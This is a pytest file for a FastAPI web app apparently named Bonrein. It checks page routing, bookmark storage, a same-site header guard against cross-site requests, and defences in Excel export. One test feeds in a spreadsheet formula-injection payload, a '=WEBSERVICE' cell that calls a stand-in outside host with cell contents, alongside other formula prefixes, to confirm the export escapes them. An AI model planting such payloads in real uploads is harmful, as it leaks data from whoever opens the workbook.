"""One website: Bonrein is the home page and the globe is the World View section."""
import os
os.environ.setdefault("BONREIN_OFFLINE", "1")
import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))
from fastapi.testclient import TestClient  # noqa: E402
from app import app  # noqa: E402

c = TestClient(app)


def test_home_is_bonrein():
    for path in ("/", "/ib"):
        r = c.get(path)
        assert r.status_code == 200 and "<title>Bonrein IB Suite</title>" in r.text
        assert 'href="/world"' in r.text and "World View" in r.text


def test_world_view_is_globe():
    for path in ("/world", "/globe"):
        r = c.get(path)
        assert r.status_code == 200 and "World View · Bonrein" in r.text
        assert 'id="globe"' in r.text and 'href="/"' in r.text


def test_home_and_bookmark_assets():
    r = c.get("/static/ib-home.js")
    assert r.status_code == 200 and "function showPage" in r.text and "function openBookmark" in r.text
    assert r.headers.get("cache-control") == "no-cache"  # style/script updates show without a hard refresh
    assert 'src="/static/ib-home.js"' in c.get("/").text
    assert 'id="world-bm"' in c.get("/world").text and 'id="bonrein-back"' in c.get("/world").text


def test_bookmarks_persist_in_store():
    from bonrein.ib import store
    b = store.save("bookmark", {"section": "ib", "name": "Test DCF", "tool": "dcf", "inputs": {"ticker": "DEMO"}, "result": {"metrics": []}})
    try:
        r = c.get("/api/ib/store/bookmark")
        got = [x for x in r.json() if x["id"] == b["id"]]
        assert got and got[0]["name"] == "Test DCF" and got[0]["inputs"]["ticker"] == "DEMO"
        c.post("/api/ib/store/bookmark", json={**got[0], "name": "Renamed"}, headers={"X-Bonrein": "1"})
        assert store.get("bookmark", b["id"])["name"] == "Renamed"
    finally:
        c.delete(f"/api/ib/store/bookmark/{b['id']}", headers={"X-Bonrein": "1"})
    assert store.get("bookmark", b["id"]) is None


def test_personal_tracker_is_reachable_from_every_section():
    """First-time-setup round: run.bat opens /, which had no way to reach /me."""
    from pathlib import Path
    web = Path(__file__).resolve().parents[1] / "web"
    for f in ("ib.html", "index.html", "ib-home.js"):
        assert 'href="/me"' in (web / f).read_text(encoding="utf-8"), f


def test_ib_changes_need_the_same_site_header():
    """Attacker pass 2: /api/ib took uploads and edits from a plain cross-site form (no custom header possible)."""
    from bonrein.ib import store
    b = store.save("bookmark", {"section": "ib", "name": "Keep", "tool": "dcf", "inputs": {}, "result": {}})
    try:
        assert c.post("/api/ib/upload", files={"file": ("x.csv", b"a,b\n1,2\n", "text/csv")}).status_code == 403
        assert c.delete(f"/api/ib/store/bookmark/{b['id']}").status_code == 403
        assert store.get("bookmark", b["id"]) is not None
        assert c.post("/api/ib/settings", json={"offline": True}).status_code == 403
        assert c.post("/api/ask", json={"question": "hi"}).status_code == 403
        assert c.get("/api/ib/store/bookmark").status_code == 200          # reading is unchanged
    finally:
        store.delete("bookmark", b["id"])


def test_excel_export_never_turns_uploaded_text_into_formulas():
    """Attacker pass 2: an uploaded cell '=WEBSERVICE(...)' came back as a live formula in the exported workbook."""
    import io
    from openpyxl import load_workbook
    from bonrein.ib.export import xl_text
    H = {"X-Bonrein": "1"}
    evil = b'name,amount\n=WEBSERVICE("http://example.invalid/"&A1),1\n+SUM(1),2\n-2+3,3\n@SUM(1),4\nplain,5\n'
    up = c.post("/api/ib/upload", files={"file": ("=evil.csv", evil, "text/csv")}, headers=H)
    assert up.status_code == 200, up.text
    r = c.post("/api/ib/export/upload?fmt=xlsx", json={"file": up.json()["id"]}, headers=H)
    assert r.status_code == 200, r.text[:300]
    wb = load_workbook(io.BytesIO(r.content))
    cells = [cell for ws in wb.worksheets for row in ws.iter_rows() for cell in row]
    assert not [c_.coordinate for c_ in cells if c_.data_type == "f"]                 # no live formulas at all
    texts = [c_.value for c_ in cells if isinstance(c_.value, str)]
    assert any(t.startswith("'=WEBSERVICE") for t in texts)
    assert xl_text("-2+3") == "'-2+3" and xl_text(-5) == -5 and xl_text("plain") == "plain"
